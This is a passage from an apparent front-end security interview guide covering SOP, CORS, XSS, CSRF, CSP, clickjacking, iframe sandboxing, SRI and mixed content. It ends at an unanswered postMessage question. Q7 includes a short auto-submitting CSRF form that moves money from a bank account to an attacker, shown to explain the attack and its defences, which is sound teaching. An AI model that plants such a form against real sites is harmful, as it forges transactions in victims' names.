  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="130,140 142,152"/>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="130,152 142,140"/>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="131" y="170" text-anchor="middle">no header: blocked</text>
  <polyline stroke="currentColor" stroke-opacity=".65" stroke-width="1.6" stroke-dasharray="5 4" fill="none" points="10,186 390,186"/>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="62,212 190,212"/>
  <path fill="currentColor" fill-opacity=".8" d="M198,212L190,216.5L190,207.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="131" y="204" text-anchor="middle">fetch</text>
  <polyline stroke="currentColor" stroke-opacity=".8" stroke-width="1.8" fill="none" points="200,212 328,212"/>
  <path fill="currentColor" fill-opacity=".8" d="M336,212L328,216.5L328,207.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="269" y="204" text-anchor="middle">sent</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="338,248 210,248"/>
  <path fill="var(--accent)" d="M202,248L210,243.5L210,252.5Z"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="269" y="240" text-anchor="middle">200, data</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="269" y="264" text-anchor="middle">allows origin</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="269" y="279" text-anchor="middle">a.example</text>
  <polyline stroke="var(--accent)" stroke-width="2.4" fill="none" points="200,248 72,248"/>
  <path fill="var(--accent)" d="M64,248L72,243.5L72,252.5Z"/>
  <text fill="var(--accent)" font-size="12.5" font-weight="600" x="131" y="240" text-anchor="middle">readable</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="304" text-anchor="middle">CORS is the server opting an origin in.</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="319" text-anchor="middle">It does not stop a caller that is not a browser.</text>
</svg>
```

**Key terms**

- **Origin** — the tuple `(scheme, host, port)`. `https://a.example` ≠ `http://a.example` ≠ `https://a.example:8443` ≠ `https://b.example`.
- **Same-origin policy (SOP)** — the browser default: script may not read responses/DOM/storage from another origin.
- **CORS** — server-driven relaxation of SOP via `Access-Control-Allow-*` headers, letting named origins read cross-origin responses.
- **Preflight** — an automatic `OPTIONS` request the browser sends before "non-simple" cross-origin requests to check permission.
- **CSP (Content-Security-Policy)** — a header restricting which sources of script/style/etc. may load and execute; the main XSS mitigation.
- **XSS** — injection of attacker script into your page, running in your origin.
- **CSRF** — tricking a logged-in user's browser into sending a state-changing request using its ambient cookies.
- **Clickjacking** — overlaying your page invisibly in an iframe to hijack clicks; blocked by `frame-ancestors`/`X-Frame-Options`.
- **`iframe sandbox`** — attribute that strips an embedded frame's capabilities (scripts, forms, same-origin) unless re-granted.
- **Subresource Integrity (SRI)** — an `integrity` hash on `<script>`/`<link>` so the browser rejects a tampered CDN file.
- **Mixed content** — HTTPS page loading HTTP subresources; browsers block/upgrade it.
- **`credentials` mode** — whether a cross-origin `fetch` sends cookies (`include`) — requires matching CORS credential headers.

**Why interviewers ask this**

Front-end security separates people who ship features from people who ship *safe* features. Junior signal: thinks CORS is an error to "turn off," disables it with `Access-Control-Allow-Origin: *` on a credentialed API, stores tokens in localStorage. Senior signal: explains SOP as the default and CORS as a *server's* deliberate opt-in (not something the client bypasses), knows a preflight is triggered by custom headers/methods, can sketch a CSP that kills inline-script XSS, pairs `SameSite` with CSRF tokens, and reflexively pairs each risk with its mitigation. Because front-end bugs (XSS especially) are among the most common real-world breaches, interviewers use this to gauge whether you'll be a liability. It also reveals whether you understand the boundary between browser-enforced controls and server responsibilities.

**Common confusions**

- "CORS protects my server" — no. CORS *relaxes* SOP for browsers; it doesn't stop non-browser clients (curl, servers) at all. It protects *users* from a page reading another origin's data, not your API from being called.
- "`Access-Control-Allow-Origin: *` is a safe default" — it forbids credentials and, on a sensitive API, can expose data; never combine `*` with credentialed requests.
- "CSP stops all XSS" — it mitigates and limits impact (especially inline script), but a permissive policy or a `'unsafe-inline'` escape hatch reopens the door. Output encoding is still primary.
- "CSRF needs XSS" — no; CSRF works *without* running script on your site, by abusing the browser auto-sending cookies from another site.
- "SOP blocks cross-origin requests" — it doesn't block *sending* them (forms/images/scripts fire cross-origin freely); it blocks *reading the response* via script.
- "An iframe is isolated by default" — a same-origin iframe shares your origin; isolation needs `sandbox` and/or a different origin.

**What follows from this topic**

This is the browser-side face of the Security primer — cross-reference it for the protocol/server depth on XSS, CSRF, TLS, and auth. SOP and CORS tie into the HTTP/networking material (preflights are extra round trips; cross-ref Networking for the wire view). The XSS ↔ storage link runs back to Cookies, Sessions & Web Storage (why `HttpOnly` matters). CSP and SRI touch the loading-performance topic (they constrain what and how you load). Treat every browser mechanism here as one layer of defence in depth; the interview reward is showing you never rely on just one.

### Q1. What exactly is an "origin"?

An origin is the tuple **(scheme, host, port)**. Two URLs are same-origin only if all three match:

```
https://app.example.com          ← base
https://app.example.com/other    ✓ same origin (path doesn't matter)
http://app.example.com           ✗ different scheme
https://app.example.com:8443     ✗ different port
https://api.example.com          ✗ different host (subdomain counts)
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 278" role="img" aria-label="A URL split into scheme, host, port and path, and two origins nested inside one site" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">What makes an origin, and what makes a site</text>
  <rect x="10" y="34" width="66" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="43.0" y="53.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">https://</text>
  <text x="43.0" y="80" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">scheme</text>
  <rect x="80" y="34" width="136" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="148.0" y="53.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">app.example.com</text>
  <text x="148.0" y="80" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">host</text>
  <rect x="220" y="34" width="62" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="251.0" y="53.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">:8443</text>
  <text x="251.0" y="80" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">port</text>
  <rect x="300" y="34" width="78" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="339.0" y="53.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">/other</text>
  <text x="339" y="80" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">path: ignored</text>
  <text x="148" y="102" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Origin: all three must match</text>
  <rect x="14" y="122" width="372" height="108" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="200" y="142" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">One site: example.com</text>
  <rect x="28" y="154" width="140" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="98.0" y="175.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">app.example.com</text>
  <rect x="232" y="154" width="140" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="302.0" y="175.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">api.example.com</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="175.0,171.0 225.0,171.0"/>
  <path d="M232.0,171.0L225.0,175.0L225.0,167.0Z" fill="currentColor" fill-opacity=".75"/>
  <path d="M168.0,171.0L175.0,167.0L175.0,175.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="212" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">same-site, but cross-origin</text>
  <text x="200" y="253" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The same-origin policy works per origin,</text>
  <text x="200" y="270" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">SameSite cookies work per site.</text>
</svg>
```

Note "site" is looser than "origin" — a *site* is roughly the registrable domain (`example.com`), so `app.` and `api.example.com` are *same-site but cross-origin*. That distinction matters: SOP works at origin granularity, while `SameSite` cookies work at site granularity.

### Q2. What is the same-origin policy and what does it actually block?

SOP is the browser's default isolation: **script from origin A cannot read data from origin B.** Concretely it blocks script from:

- Reading the **response body** of a cross-origin `fetch`/XHR.
- Accessing the **DOM** of a cross-origin iframe.
- Reading another origin's **cookies**, `localStorage`, or IndexedDB.

Crucially, SOP does **not** block *sending* cross-origin requests. A form can POST to any origin, an `<img>` can load any URL, a `<script src>` can pull from any host — the request goes out (and side effects happen), the browser just hides the *response* from your script. That gap is exactly what CSRF exploits (side effect without needing to read the response).

### Q3. Explain CORS and how it relaxes the same-origin policy.

CORS (Cross-Origin Resource Sharing) is how a **server opts specific origins into** reading its responses, punching a controlled hole in SOP. The browser enforces it based on response headers the server sends:

```http
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: GET, POST
Access-Control-Allow-Headers: Content-Type, Authorization
Access-Control-Allow-Credentials: true
```

Key mental correction: CORS is a **server-side grant**, not a client-side bypass. The client can't "disable CORS"; the *server* decides who may read its data, and the *browser* enforces that decision. It also only governs browsers — curl or a server-to-server call ignores CORS entirely. So CORS protects *your users* from a malicious page reading another origin's data; it is not access control for your API.

### Q4. Simple vs preflighted requests — what triggers a preflight?

The browser sends an automatic **`OPTIONS` preflight** before "non-simple" cross-origin requests to ask permission first.

A request is **simple** (no preflight) only if it's `GET`/`POST`/`HEAD`, uses only safelisted headers, and its `Content-Type` is `application/x-www-form-urlencoded`, `multipart/form-data`, or `text/plain`.

It's **preflighted** if it uses any other method (`PUT`, `DELETE`, `PATCH`), custom headers (`Authorization`, `X-*`), or `Content-Type: application/json` — which covers most real JSON APIs.

```http
OPTIONS /api/users HTTP/1.1
Origin: https://app.example.com
Access-Control-Request-Method: PUT
Access-Control-Request-Headers: Content-Type

HTTP/1.1 204 No Content
Access-Control-Allow-Origin: https://app.example.com
Access-Control-Allow-Methods: PUT
Access-Control-Allow-Headers: Content-Type
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 286" role="img" aria-label="The browser sends OPTIONS and gets permission before it sends the real PUT" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">A preflighted PUT</text>
  <rect x="20" y="30" width="90" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="65.0" y="48.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Browser</text>
  <rect x="290" y="30" width="90" height="28" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="335.0" y="48.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">API server</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="65.0,58.0 65.0,248.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="335.0,58.0 335.0,248.0"/>
  <text x="200" y="80" text-anchor="middle" font-size="11.5" fill="var(--accent)">OPTIONS: may I send PUT?</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="65.0,87.0 328.0,87.0"/>
  <path d="M335.0,87.0L328.0,91.0L328.0,83.0Z" fill="var(--accent)"/>
  <text x="200" y="113" text-anchor="middle" font-size="11.5" fill="var(--accent)">204 Allow-Methods: PUT</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="335.0,120.0 72.0,120.0"/>
  <path d="M65.0,120.0L72.0,116.0L72.0,124.0Z" fill="var(--accent)"/>
  <text x="200" y="140" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">the extra round trip</text>
  <text x="200" y="180" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">PUT /api/users</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="65.0,187.0 328.0,187.0"/>
  <path d="M335.0,187.0L328.0,191.0L328.0,183.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="215" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">response</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="335.0,222.0 72.0,222.0"/>
  <path d="M65.0,222.0L72.0,218.0L72.0,226.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="261" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Access-Control-Max-Age caches the permission,</text>
  <text x="200" y="278" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">so later calls can skip the first pair.</text>
</svg>
```

Preflights add a round trip; cache them with `Access-Control-Max-Age` to avoid re-asking on every call.

### Q5. How do credentials (cookies) interact with CORS?

By default a cross-origin `fetch` sends **no cookies**. To include them you set `credentials: 'include'`, and the server must respond with specific headers:

```javascript
fetch('https://api.example.com/me', { credentials: 'include' });
```

```http
Access-Control-Allow-Origin: https://app.example.com   ← must be exact, NOT *
Access-Control-Allow-Credentials: true
```

The hard rule: with credentials you **cannot** use `Access-Control-Allow-Origin: *` — it must echo the exact origin, and you must send `Allow-Credentials: true`. This prevents a wildcard-configured API from leaking authenticated data to any origin. Also, cross-site cookies now need `SameSite=None; Secure` to be sent at all.

### Q6. What is XSS and what are the browser-side defences?

XSS (Cross-Site Scripting) is injecting attacker JavaScript that runs in *your* origin — so it can read JS-accessible storage, forge requests with the user's cookies, and rewrite the page. Types: **stored** (persisted, e.g. a malicious comment), **reflected** (echoed from the URL), **DOM-based** (client-side sink like `innerHTML`).

Browser-side/front-end defences, layered:

- **Output encoding / escaping** — context-aware escape all untrusted data; treat data as text, not HTML. Primary defence.
- **Avoid dangerous sinks** — no `innerHTML`/`eval`/`document.write` with untrusted input; use `textContent`, and frameworks' auto-escaping (avoid `dangerouslySetInnerHTML`).
- **Content-Security-Policy** — blocks inline scripts and unknown sources, containing impact even if injection slips through.
- **Trusted Types** — a newer CSP feature forcing DOM-XSS sinks to accept only sanitised values.
- **`HttpOnly` cookies** — so an XSS payload can't read the session token (cross-ref the storage topic).

Cross-reference the Security primer for the full XSS taxonomy; here the emphasis is the browser mechanisms.

### Q7. What is CSRF and why doesn't it require running script on my site?

CSRF (Cross-Site Request Forgery) abuses the browser **auto-attaching cookies**. A user logged into `bank.example` visits `evil.example`, which triggers a request to the bank:

```html
<!-- On evil.example — no script needed -->
<form action="https://bank.example/transfer" method="POST">
  <input name="to" value="attacker"><input name="amount" value="1000">
</form>
<script>document.forms[0].submit()</script>
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 284" role="img" aria-label="A page on evil.example makes the victim's browser post to the bank, and the bank's cookie goes with it" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">CSRF: the browser brings the cookie</text>
  <rect x="8" y="30" width="104" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="60.0" y="49.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">evil.example</text>
  <rect x="146" y="30" width="108" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200.0" y="49.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">your browser</text>
  <rect x="288" y="30" width="104" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="340.0" y="49.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">bank.example</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="60.0,60.0 60.0,240.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="200.0,60.0 200.0,240.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="340.0,60.0 340.0,154.0"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" stroke-dasharray="5 4" points="340.0,180.0 340.0,240.0"/>
  <text x="130" y="84" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">auto-submits form</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="60.0,92.0 193.0,92.0"/>
  <path d="M200.0,92.0L193.0,96.0L193.0,88.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="270" y="116" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">POST /transfer</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="200.0,124.0 333.0,124.0"/>
  <path d="M340.0,124.0L333.0,128.0L333.0,120.0Z" fill="var(--accent)"/>
  <text x="270" y="142" text-anchor="middle" font-size="11.5" fill="var(--accent)">+ session cookie</text>
  <rect x="294" y="154" width="92" height="26" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="340.0" y="171.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">transfer runs</text>
  <text x="270" y="202" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">response</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="340.0,210.0 207.0,210.0"/>
  <path d="M200.0,210.0L207.0,206.0L207.0,214.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="130" y="214" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">SOP hides it</text>
  <text x="200" y="259" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The attacker reads nothing and needs nothing back.</text>
  <text x="200" y="276" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">SameSite=Lax or Strict keeps the cookie off this POST.</text>
</svg>
```

The browser sends the bank's session cookie along automatically (ambient authority), so the transfer executes as the victim. It needs **no XSS** and can't read the response (SOP hides it) — it only needs the *side effect*.

Browser-side defences: **`SameSite=Lax/Strict` cookies** (stop the cookie riding cross-site requests), **anti-CSRF tokens** (a per-session secret the attacker can't read due to SOP), checking **`Origin`/`Referer`**, and requiring non-simple content types that force a CORS preflight the attacker can't satisfy.

### Q8. Contrast XSS and CSRF and their mitigations.

| | XSS | CSRF |
|---|---|---|
| Attacker capability | Runs script in your origin | Makes browser send an authed request |
| Needs script on your site | Yes | No |
| Can read the response | Yes (same origin) | No (SOP hides it) |
| Root cause | Unescaped untrusted input | Ambient cookie auth |
| Primary defence | Output encoding + CSP | `SameSite` + anti-CSRF token |
| Storage angle | `HttpOnly` limits token theft | `SameSite` limits cookie sending |

Key point for interviews: they're different classes. XSS is a *code injection* problem (fix by not executing untrusted data); CSRF is a *request forgery* problem (fix by not trusting ambient cookies alone). `HttpOnly` helps XSS-token-theft but does nothing for CSRF; `SameSite` helps CSRF but nothing for XSS.

### Q9. How does a Content-Security-Policy mitigate XSS? Sketch one.

CSP is a response header (or meta tag) that whitelists where resources may load from and, critically, **disables inline script** by default — which defeats most injected `<script>` and inline event handlers even if injection succeeds.

```http
Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-r4nd0m';
  style-src 'self';
  img-src 'self' data:;
  object-src 'none';
  base-uri 'self';
  frame-ancestors 'none'
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 254" role="img" aria-label="Scripts pass a content security policy: own files and nonce-tagged scripts run, injected ones are blocked" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">CSP decides which scripts may run</text>
  <rect x="150" y="34" width="100" height="162" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="200" y="92" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">script-src</text>
  <text x="200" y="112" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">'self'</text>
  <text x="200" y="130" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">'nonce-r4nd0m'</text>
  <rect x="8" y="34" width="114" height="46" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="65" y="53" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">your own file</text>
  <text x="65" y="69" text-anchor="middle" font-size="10.5" font-family="ui-monospace,Menlo,monospace" fill="currentColor" fill-opacity=".85">/app.js</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="122.0,57.0 143.0,57.0"/>
  <path d="M150.0,57.0L143.0,61.0L143.0,53.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="250.0,57.0 283.0,57.0"/>
  <path d="M290.0,57.0L283.0,61.0L283.0,53.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="290" y="40" width="98" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="339.0" y="61.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">runs</text>
  <rect x="8" y="92" width="114" height="46" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="65" y="111" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">your inline script</text>
  <text x="65" y="127" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">nonce=r4nd0m</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="122.0,115.0 143.0,115.0"/>
  <path d="M150.0,115.0L143.0,119.0L143.0,111.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="250.0,115.0 283.0,115.0"/>
  <path d="M290.0,115.0L283.0,119.0L283.0,111.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="290" y="98" width="98" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="339.0" y="119.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">runs</text>
  <rect x="8" y="150" width="114" height="46" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="65" y="169" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">injected inline</text>
  <text x="65" y="185" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">no nonce</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="122.0,173.0 143.0,173.0"/>
  <path d="M150.0,173.0L143.0,177.0L143.0,169.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="290" y="156" width="98" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="339.0" y="177.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">blocked</text>
  <text x="200" y="229" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The injection still happened: CSP limits the damage.</text>
  <text x="200" y="246" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Escaping untrusted data is the first defence.</text>
</svg>
```

- `script-src 'self'` + a per-request **nonce** means only your scripts and nonce-tagged inline scripts run; an injected `<script>` without the nonce is blocked.
- Avoid `'unsafe-inline'`/`'unsafe-eval'` — they reopen the hole.
- `object-src 'none'` and `base-uri 'self'` close common bypasses.

CSP is a *mitigation/defence-in-depth*, not a substitute for escaping — it limits the blast radius when an XSS bug exists.

### Q10. What is clickjacking and how do you prevent it?

Clickjacking overlays your page in a **transparent iframe** on the attacker's site so the victim, thinking they're clicking the attacker's UI, actually clicks your app (e.g. a "delete account" or "confirm payment" button).

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 268" role="img" aria-label="The victim sees a harmless button while a transparent frame of your page sits on top with a dangerous one" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Clickjacking: the click lands on your page</text>
  <text x="98" y="40" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">What the victim sees</text>
  <rect x="14" y="50" width="168" height="118" rx="6" fill="currentColor" fill-opacity="0.12" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="98" y="72" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">attacker's page</text>
  <rect x="44" y="104" width="108" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="98.0" y="125.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Play</text>
  <text x="302" y="40" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">What is really on top</text>
  <rect x="218" y="50" width="168" height="118" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5" stroke-dasharray="4 3"/>
  <text x="302" y="72" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">your page, invisible</text>
  <rect x="238" y="104" width="128" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="302.0" y="125.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Delete account</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="152.0,121.0 231.0,121.0"/>
  <path d="M238.0,121.0L231.0,125.0L231.0,117.0Z" fill="var(--accent)"/>
  <text x="98" y="158" text-anchor="middle" font-size="11.5" fill="var(--accent)">click</text>
  <text x="200" y="194" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Same spot on the screen, so the click goes to the frame.</text>
  <text x="200" y="222" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Content-Security-Policy: frame-ancestors 'none'</text>
  <text x="200" y="260" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">With this header no site may put your page in a frame.</text>
</svg>
```

Browser-side defences — tell browsers who may frame you:

```http
Content-Security-Policy: frame-ancestors 'none'        ← modern, preferred
X-Frame-Options: DENY                                   ← legacy fallback
```

- **`frame-ancestors`** (CSP) — specify exactly which origins may embed you (`'none'`, `'self'`, or a list). Supersedes `X-Frame-Options` and is more flexible.
- **`X-Frame-Options: DENY`/`SAMEORIGIN`** — older header, still worth sending for old browsers.

Set these on any page with authenticated, state-changing actions.

### Q11. What does the `iframe sandbox` attribute do?

`sandbox` strips an embedded frame's capabilities to a minimum, then lets you re-grant only what's needed — the principle of least privilege for embeds:

```html
<iframe src="https://untrusted.example/widget"
        sandbox="allow-scripts allow-forms"></iframe>
```

With a bare `sandbox` (no tokens): scripts blocked, forms blocked, treated as a **unique/opaque origin** (so it can't touch your cookies/storage/DOM), popups/top-navigation blocked, plugins blocked. You opt features back in with tokens: `allow-scripts`, `allow-forms`, `allow-same-origin`, `allow-popups`, etc.

Sharp edge: granting **both** `allow-scripts` and `allow-same-origin` to content from your own origin lets it remove its own sandbox, so don't combine them for same-origin untrusted content. Use `sandbox` for any third-party or user-provided embed.

### Q12. What is Subresource Integrity and what attack does it stop?

SRI lets you pin a cryptographic hash on an external `<script>`/`<link>` so the browser **refuses to run a file that's been tampered with** — defending against a compromised CDN or a man-in-the-middle swapping the asset:

```html
<script src="https://cdn.example/lib.js"
        integrity="sha384-oqVuAfXRKap7fdgcCY5uykM6+R9GqQ8K/uxy9rx7HNQlGYl1kPzQho1wx4JwY8wC"
        crossorigin="anonymous"></script>
```

The browser hashes the fetched bytes and blocks execution if they don't match. Use it for any third-party script you load by URL. Trade-off: you must update the hash whenever the file legitimately changes, so SRI suits versioned/immutable URLs, not files that mutate under a stable URL.

### Q13. What is mixed content and how does the browser handle it?

Mixed content is an **HTTPS page loading resources over plain HTTP** — those subresources are interceptable/injectable, undermining the page's security.

Browsers split it:
- **Active mixed content** (scripts, iframes, CSS, XHR/fetch) — **blocked outright**, because a MITM could alter it to run code.
- **Passive mixed content** (images, video, audio) — historically warned, now increasingly blocked or auto-upgraded.

Fixes: serve every subresource over HTTPS, and use `Content-Security-Policy: upgrade-insecure-requests` to have the browser rewrite `http://` subresource URLs to `https://` automatically. The rule of thumb: an HTTPS page must load *only* HTTPS resources.

### Q14. Is `postMessage` a safe way to communicate across origins? What must you check?

